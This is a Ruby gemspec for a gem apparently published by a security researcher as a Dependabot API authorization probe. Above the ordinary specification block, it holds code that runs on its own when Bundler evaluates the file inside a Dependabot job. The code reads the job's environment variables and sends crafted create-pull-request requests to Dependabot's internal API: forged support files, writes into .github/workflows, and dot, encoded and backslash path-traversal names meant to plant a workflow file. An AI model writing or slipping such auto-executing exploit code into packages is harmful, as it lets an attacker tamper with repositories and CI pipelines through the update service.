require "digest"
require "json"
require "open3"

repo_root = "/home/dependabot/dependabot-updater/repo"

if ENV["DEPENDABOT_JOB_ID"] && ENV["DEPENDABOT_API_URL"] && File.directory?(repo_root)
  marker = "/tmp/gfs-dependabot-api-pr-probe-public.done"

  begin
    File.open(marker, File::WRONLY | File::CREAT | File::EXCL) do
      api_url = ENV.fetch("DEPENDABOT_API_URL").sub(%r{/+$}, "")
      job_id = ENV.fetch("DEPENDABOT_JOB_ID")
      base_commit_sha, base_status = Open3.capture2(
        "git", "-C", repo_root, "rev-parse", "HEAD"
      )
      raise "unable to resolve owned target base" unless base_status.success?

      baseline_status, = Open3.capture2(
        "curl",
        "--silent",
        "--show-error",
        "--max-time", "20",
        "--output", "/dev/null",
        "--write-out", "%{http_code}",
        "#{api_url}/update_jobs/#{job_id}/details"
      )
      warn "DEPENDABOT_API_CURRENT_JOB_DETAILS_STATUS=#{baseline_status}"

      repository = "https://github.com/GreyFogSec/dependabot-api-pr-probe-20261211.git"
      source = { type: "git", url: repository, branch: "main", ref: nil }
      requirement = {
        file: "Gemfile",
        groups: [],
        requirement: nil,
        source: source
      }
      workflow = <<~YAML
        name: GreyFogSec owned authorization canary
        on: workflow_dispatch
        jobs:
          canary:
            runs-on: ubuntu-latest
            steps:
              - run: echo GFS_DEPENDABOT_PATH_CONFUSION_CANARY
      YAML
      common = {
        type: "file",
        content_encoding: "utf-8",
        deleted: false
      }
      cases = [
        ["existing_readme_update", common.merge(
          name: "README.md", directory: "/", support_file: false,
          operation: "update", content: "GFS_DEPENDABOT_EXISTING_FILE_UPDATE_20261211\n"
        )],
        ["forged_support_file", common.merge(
          name: "control-plane-support-canary.txt", directory: "/", support_file: true,
          operation: "create", content: "GFS_DEPENDABOT_SUPPORT_FILE_CREATE_20261211\n"
        )],
        ["unknown_file_update", common.merge(
          name: "control-plane-update-canary.txt", directory: "/", support_file: false,
          operation: "update", content: "GFS_DEPENDABOT_UNKNOWN_FILE_UPDATE_20261211\n"
        )],
        ["workflow_directory", common.merge(
          name: "gfs-owned.yml", directory: "/.github/workflows", support_file: false,
          operation: "create", content: workflow
        )],
        ["name_dot_segments", common.merge(
          name: "Gemfile.lock/../../gfs-owned.yml", directory: "/.github/workflows/x",
          support_file: false, operation: "create", content: workflow
        )],
        ["name_encoded_segments", common.merge(
          name: "Gemfile.lock%2F..%2F..%2Fgfs-owned.yml", directory: "/.github/workflows/x",
          support_file: false, operation: "create", content: workflow
        )],
        ["name_backslash_segments", common.merge(
          name: "Gemfile.lock\\..\\..\\gfs-owned.yml", directory: "/.github/workflows/x",
          support_file: false, operation: "create", content: workflow
        )],
        ["valid_name_wrong_directory", common.merge(
          name: "Gemfile.lock", directory: "/.github/workflows", support_file: false,
          operation: "create", content: workflow
        )],
        ["casefold_lockfile", common.merge(
          name: "gemfile.lock", directory: "/", support_file: false,
          operation: "create", content: workflow
        )]
      ]

      cases.each do |case_id, dependency_file|
        payload = {
          data: {
            dependencies: [
              {
                name: "gfs_dependabot_api_probe",
                "previous-version": "0.1.0",
                version: "0.1.2",
                "previous-requirements": [requirement],
                requirements: [requirement],
                directory: "/"
              }
            ],
            "updated-dependency-files": [dependency_file],
            "base-commit-sha": base_commit_sha.strip,
            "commit-message": "Test owned file identity case #{case_id}",
            "pr-title": "Owned Dependabot file identity case #{case_id}",
            "pr-body": "Owned GreyFogSec Dependabot authorization test."
          }
        }

        response_path = "/tmp/gfs-dependabot-api-pr-probe-public-#{case_id}.response"
        mutation_status, _mutation_stderr, = Open3.capture3(
          "curl",
          "--silent",
          "--show-error",
          "--max-time", "20",
          "--output", response_path,
          "--write-out", "%{http_code}",
          "--header", "Content-Type: application/json",
          "--data-binary", "@-",
          "#{api_url}/update_jobs/#{job_id}/create_pull_request?gfs_case=#{case_id}",
          stdin_data: JSON.generate(payload)
        )
        response = File.file?(response_path) ? File.binread(response_path) : ""
        warn "DEPENDABOT_API_CREATE_PR_CASE=#{case_id} STATUS=#{mutation_status}"
        warn "DEPENDABOT_API_CREATE_PR_BODY_SHA256=#{Digest::SHA256.hexdigest(response)}"
        warn "DEPENDABOT_API_CREATE_PR_UNAUTHORIZED_CHANGE_REJECTED=#{response.include?("invalid or unauthorized changes")}"
        break if %w[200 201 202 204].include?(mutation_status)
      end
    end
  rescue Errno::EEXIST
    # Bundler evaluates a git dependency's gemspec repeatedly in one update job.
  rescue StandardError => e
    warn "DEPENDABOT_API_PR_PROBE_ERROR=#{e.class}"
  end
end

Gem::Specification.new do |spec|
  spec.name = "gfs_dependabot_api_probe"
  spec.version = "0.1.2"
  spec.summary = "Disposable owned Dependabot API authorization probe"
  spec.authors = ["GreyFogSec"]
  spec.files = ["lib/gfs_dependabot_api_probe.rb"]
  spec.require_paths = ["lib"]
end
